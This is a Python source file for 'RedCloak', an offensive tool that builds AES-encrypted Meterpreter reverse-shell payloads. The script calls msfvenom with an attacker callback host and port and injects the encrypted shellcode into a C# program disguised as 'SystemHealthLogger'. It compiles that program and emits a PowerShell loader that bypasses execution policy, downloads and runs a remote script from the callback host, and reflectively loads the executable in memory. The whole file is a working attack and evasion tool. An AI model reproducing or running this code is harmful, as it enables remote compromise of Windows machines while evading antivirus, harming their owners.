import os
import subprocess
import sys
import shutil
import gzip
import base64
import time
import hashlib
from io import BytesIO
import re
import argparse
from colorama import init, Fore, Style
from Crypto.Cipher import AES
from Crypto.Util.Padding import pad

# =========================================================
# RedCloak Banner
# =========================================================

def print_banner():
    banner = f"""{Fore.RED}
  _____          _  _____ _             _
 |  __ \\        | |/ ____| |           | |
 | |__) |___  __| | |    | | ___   __ _| | __
 |  _  // _ \\/ _` | |    | |/ _ \\ / _` | |/ /
 | | \\ \\  __/ (_| | |____| | (_) | (_| |   <
 |_|  \\_\\___|\\__,_|\\_____|_|\\___/ \\__,_|_|\\_\\
{Style.RESET_ALL}
{Fore.CYAN}RedCloak | AES Shellcode Builder
Author     : Narasimha Tiruveedula
Github     : github.com/Alien0ne
LinkedIn   : linkedin.com/in/narasimhatiruveedula/
Discord    : .alienone{Style.RESET_ALL}
"""
    print(banner)

# =========================================================
# RedCloak Progress Bar
# =========================================================

init(autoreset=True)

def redclock(steps, delay=0.2):
    for i, step in enumerate(steps, 1):
        bar = "■" * i + "□" * (len(steps) - i)
        print(Fore.RED + f"[{bar}] {step}")
        time.sleep(delay)
    print()

# =========================================================
# AES-256 ENCRYPTION (CryptoAPI-compatible)
# =========================================================

def aes_encrypt(shellcode_path, output_dir):
    with open(shellcode_path, "rb") as f:
        shellcode = f.read()

    key_material = os.urandom(32)
    derived_key = hashlib.sha256(key_material).digest()
    iv = b'\x00' * 16

    cipher = AES.new(derived_key, AES.MODE_CBC, iv)
    ciphertext = cipher.encrypt(pad(shellcode, AES.block_size))

    b64_key = base64.b64encode(key_material).decode()
    b64_ct = base64.b64encode(ciphertext).decode()

    payload_path = os.path.join(output_dir, "payload.txt")
    with open(payload_path, "w") as f:
        f.write("=== AES Key (Base64) ===\n")
        f.write(b64_key + "\n\n")
        f.write("=== Encrypted Shellcode (Base64) ===\n")
        f.write(b64_ct + "\n")

    return b64_key, b64_ct

# =========================================================
# ARGPARSE (CLI MODE)
# =========================================================

def parse_args():
    parser = argparse.ArgumentParser(
        description="RedCloak — AES-encrypted Meterpreter payload builder (OSEP-ready)",
        formatter_class=argparse.RawTextHelpFormatter
    )

    parser.add_argument(
        "--lhost",
        required=True,
        help="Callback IP address (C2)"
    )

    parser.add_argument(
        "--lport",
        required=True,
        help="Callback port"
    )

    parser.add_argument(
        "--payload",
        required=True,
        choices=[
            "windows/x64/meterpreter/reverse_tcp",
            "windows/x64/meterpreter/reverse_https"
        ],
        help="Payload type"
    )

    return parser.parse_args()

# =========================================================
# DEPENDENCY CHECK
# =========================================================

def check_dependencies():
    missing = []
    if not shutil.which("msfvenom"):
        missing.append("msfvenom (apt install metasploit-framework)")
    if not shutil.which("mcs"):
        missing.append("mcs (apt install mono-mcs)")

    if missing:
        print(Fore.RED + "[-] Missing dependencies:")
        for m in missing:
            print(Fore.RED + f"    - {m}")
        sys.exit(1)

    redclock([
        "Initializing RedCloak...",
        "msfvenom located",
        "Mono compiler located",
        "All dependencies ready"
    ])

# =========================================================
# MAIN
# =========================================================

if __name__ == "__main__":
    args = parse_args()
    payload = args.payload
    lhost = args.lhost
    lport = args.lport

    print_banner()
    check_dependencies()

    # =========================================================
    # PATH SETUP
    # =========================================================

    BASE_DIR = os.path.abspath(os.path.dirname(__file__))

    CS_DIR = os.path.join(BASE_DIR, "SystemHealthLogger", "SystemHealthLogger")
    PROGRAM_CS = os.path.join(CS_DIR, "Program.cs")
    ASSEMBLY_INFO = os.path.join(CS_DIR, "Properties", "AssemblyInfo.cs")

    # =========================================================
    # OUTPUT DIRECTORY
    # =========================================================

    folder = f"{payload.replace('/', '_')}_{lhost.replace('.', '_')}_{lport}"
    OUTDIR = os.path.join(BASE_DIR, "output", folder)
    os.makedirs(OUTDIR, exist_ok=True)

    redclock([
        "Payload parameters locked",
        "Creating output directory",
        "Operation sandbox ready"
    ])

    # =========================================================
    # MSFVENOM — generate raw shellcode
    # =========================================================

    shellcode_path = os.path.join(OUTDIR, "shellcode.bin")

    subprocess.run(
        [
            "msfvenom",
            "-p", payload,
            f"LHOST={lhost}",
            f"LPORT={lport}",
            "-f", "raw",
            "-a", "x64",
            "--platform", "windows",
            "-o", shellcode_path
        ],
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL,
        check=True
    )

    redclock([
        "Shellcode forged",
        "Payload staged",
        "Ready for encryption"
    ])

    # =========================================================
    # AES ENCRYPTION — Python (CryptoAPI-compatible)
    # =========================================================

    aes_key, enc_sc = aes_encrypt(shellcode_path, OUTDIR)

    redclock([
        "AES key generated",
        "Shellcode encrypted",
        "Crypto artifacts ready"
    ])

    # =========================================================
    # PATCH Program.cs — inject key + ciphertext
    # =========================================================

    with open(PROGRAM_CS, "r") as f:
        cs_original = f.read()

    cs_patched = re.sub(r'string\s+a\s*=\s*".*?";', f'string a = "{aes_key}";', cs_original)
    cs_patched = re.sub(r'string\s+b\s*=\s*".*?";', f'string b = "{enc_sc}";', cs_patched)

    with open(PROGRAM_CS, "w") as f:
        f.write(cs_patched)

    shutil.copy2(PROGRAM_CS, os.path.join(OUTDIR, "RedCloak.cs"))

    redclock([
        "Program.cs loaded",
        "AES key injected",
        "RedCloak.cs archived"
    ])

    # =========================================================
    # BUILD PAYLOAD — Mono mcs
    # =========================================================

    exe_path = os.path.join(OUTDIR, "SystemHealthLogger.exe")

    try:
        subprocess.run(
            [
                "mcs",
                "-platform:x64",
                "-target:exe",
                "-optimize+",
                f"-out:{exe_path}",
                "-r:System.dll",
                "-r:System.Core.dll",
                PROGRAM_CS,
                ASSEMBLY_INFO
            ],
            capture_output=True,
            text=True,
            check=True
        )
    finally:
        with open(PROGRAM_CS, "w") as f:
            f.write(cs_original)

    redclock([
        "Mono compiler invoked",
        "Payload compiled",
        "EXE ready"
    ])

    # =========================================================
    # PS1 LOADER — GZip + Base64 reflective loader
    # =========================================================

    with open(exe_path, "rb") as f:
        exe_bytes = f.read()

    buf = BytesIO()
    with gzip.GzipFile(fileobj=buf, mode="wb") as gz:
        gz.write(exe_bytes)

    b64 = base64.b64encode(buf.getvalue()).decode()

    ps1 = f"""if (-not [Environment]::Is64BitProcess -and [Environment]::Is64BitOperatingSystem) {{
    $ps64 = "$env:WINDIR\\Sysnative\\WindowsPowerShell\\v1.0\\powershell.exe"
    & $ps64 -NoProfile -ExecutionPolicy Bypass -Command "IEX (New-Object Net.WebClient).DownloadString('http://{lhost}/rev.ps1')"
    Start-Sleep -Seconds 45
    exit
}}
$ms = New-Object System.IO.MemoryStream(,[Convert]::FromBase64String("{b64}"))
$gz = New-Object System.IO.Compression.GzipStream($ms,[IO.Compression.CompressionMode]::Decompress)
$out = New-Object System.IO.MemoryStream
$gz.CopyTo($out)
[byte[]]$exeBytes = $out.ToArray()
$asm = [Reflection.Assembly]::Load($exeBytes)
[SystemHealthLogger.MainController]::Main($null)
"""

    with open(os.path.join(OUTDIR, "rev.ps1"), "w", encoding="ascii") as f:
        f.write(ps1)

    # =========================================================
    # FINALIZE
    # =========================================================

    redclock([
        "Artifacts generated",
        "Workspace cleaned",
        "RedCloak mission complete"
    ])

    print(Fore.GREEN + f"\n[+] Output ready at: {OUTDIR}")
